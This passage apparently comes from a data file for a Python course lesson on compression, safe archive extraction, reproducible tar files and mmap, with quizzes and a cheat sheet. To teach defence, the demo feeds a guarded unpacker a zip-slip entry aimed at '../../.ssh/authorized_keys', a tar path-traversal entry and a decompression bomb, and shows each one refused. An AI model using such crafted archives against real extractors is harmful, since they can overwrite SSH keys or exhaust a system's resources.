                   "many": make_zip({f"{i}.txt": "" for i in range(500)})}.items():
    try:
        print(f"{name}: {unpack(data, base / name)}")
    except Refused as e:
        print(f"{name}: refused, {e}")
print("left on the disk:", sorted(p.name for p in base.iterdir()))

raw = io.BytesIO()                                         # the same trick in a tar
with tarfile.open(fileobj=raw, mode="w") as t:
    t.addfile(tarfile.TarInfo("../outside.txt"))
raw.seek(0)
try:
    with tarfile.open(fileobj=raw) as t:
        t.extractall(base / "tar", filter="data")
except tarfile.FilterError as e:
    print("tar:", type(e).__name__)

packed = gzip.compress(bytes(10_000_000))
d = zlib.decompressobj(wbits=31)                           # 31: with a gzip header
print("with a limit:", len(d.decompress(packed, 1000)), "bytes, more to come:", not d.eof)
shutil.rmtree(base)`, out: `bomb smaller than 100 KB: True
good: ['a.txt', 'photos/sea.jpg']
slip: refused, leads outside: ../../.ssh/authorized_keys
bomb: refused, more than 1000000 bytes
many: refused, too many files
left on the disk: ['good']
tar: OutsideDestinationError
with a limit: 1000 bytes, more to come: True
` },
  codes: [{ title: 'PYTHON', name: "streams.py", local: "mmap and zstd", src: `# Compress in a stream, archives with equal bytes, and jumping with mmap
import bisect
import gzip
import hashlib
import io
import mmap
import os
import random
import shutil
import tarfile
import tempfile
import tracemalloc
import zlib
from compression import zstd

folder = tempfile.mkdtemp()
log = "".join(f"2026-12-26 03:{i % 60:02} INFO copied photo_{i}.jpg\\n" for i in range(200_000)).encode()
noise = random.Random(1).randbytes(1_000_000)               # like a photo: no repetitions
for name, pack in {"gzip": lambda d: gzip.compress(d, 6), "zstd": zstd.compress}.items():
    print(f"{name}: log under a fifth: {len(pack(log)) < len(log) / 5}, photo smaller: {len(pack(noise)) < len(noise)}")

src, dst = os.path.join(folder, "keep.log"), os.path.join(folder, "keep.log.gz")
with open(src, "wb") as f:
    f.write(log)
tracemalloc.start()
with open(src, "rb") as a, gzip.open(dst, "wb", compresslevel=6) as b:
    shutil.copyfileobj(a, b)
print("log of", len(log) // 1_000_000, "MB, memory under 4 MB:", tracemalloc.get_traced_memory()[1] < 4_000_000)
tracemalloc.stop()
with gzip.open(dst, "rt", encoding="utf-8") as f:           # line by line through the compressed file
    print("lines with photo_77:", sum("photo_77" in line for line in f))

many = [f'{{"id": {i}, "name": "photo_{i}.jpg", "saved": true}}'.encode() for i in range(1000)]
alone, together = sum(len(zlib.compress(m)) for m in many), len(zlib.compress(b"".join(many)))
print("1000 small files, together at least 5 times smaller:", alone > 5 * together)

def pack(files, when):
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as t:
        for name in sorted(files):
            info = tarfile.TarInfo(name)
            info.size, info.mtime = len(files[name]), when
            t.addfile(info, io.BytesIO(files[name]))
    return hashlib.sha256(out.getvalue()).hexdigest()[:8]
print("same bytes:", pack({"a": b"1", "b": b"2"}, 0) == pack({"b": b"2", "a": b"1"}, 0), "| with the current time:", pack({"a": b"1"}, 0) == pack({"a": b"1"}, 1))

records = os.path.join(folder, "records")                   # 100,000 sorted records of 16 bytes
with open(records, "wb") as f:
    f.writelines(b"%08d%8d" % (i * 3, i) for i in range(100_000))
touched = []
def key(i):
    touched.append(i)
    return int(m[i * 16:i * 16 + 8])
with open(records, "rb") as f, mmap.mmap(f.fileno(), 0, access=mmap.ACCESS_READ) as m:
    i = bisect.bisect_left(range(len(m) // 16), 150_000, key=key)
    print("found:", int(m[i * 16 + 8:i * 16 + 16]), "after", len(touched), "looks into", len(m), "bytes")`, out: `gzip: log under a fifth: True, photo smaller: False
zstd: log under a fifth: True, photo smaller: False
log of 9 MB, memory under 4 MB: True
lines with photo_77: 1111
1000 small files, together at least 5 times smaller: True
same bytes: True | with the current time: False
found: 50000 after 16 looks into 1600000 bytes
` }],
  quiz: [["Why does a folder of JPEG files hardly shrink in a ZIP?",["ZIP cannot read pictures","They are already compressed, there are no repetitions left","The level was too low"],1,"Then only store them: ZIP_STORED saves the time."],["Which Python version made `filter=\"data\"` the default of `tarfile`?",["3.14","3.8","It never was"],0,"For older versions write it each time, otherwise names lead outside."],["How do you protect yourself against a decompression bomb?",["Look at `info.file_size`","Check the ending of the file","Read in pieces, count along, and stop at a limit"],2,"The stated size is only a claim by the sender."]],
  cheat: ["Text shrinks, JPEG, MP4 and encrypted data do not. First compress, then encrypt.","`zstd` (3.14: `from compression import zstd`) fast and small · `gzip` everywhere · `lzma` smallest and slow.","Stream: `with gzip.open(p, \"wb\") as f: shutil.copyfileobj(src, f)`; text: `gzip.open(p, \"rt\", encoding=\"utf-8\")`.","ZIP: single files, directory at the end; tar: one stream, rights and links, `\"w:gz\"`, `\"w:zst\"` (3.14).","Foreign tar: `extractall(d, filter=\"data\")`; ZIP: check paths; always an empty folder and `rename` at the end.","Bomb: limits for bytes, number, ratio; count along; `decompressobj().decompress(data, max_length)`.","Same bytes: sort names, fixed times, `mtime=0`.","`mmap.mmap(f.fileno(), 0, access=ACCESS_READ)`: loads pages when touched; good for jumps and many processes."],
}),
/* == end mmap-compression == */
};
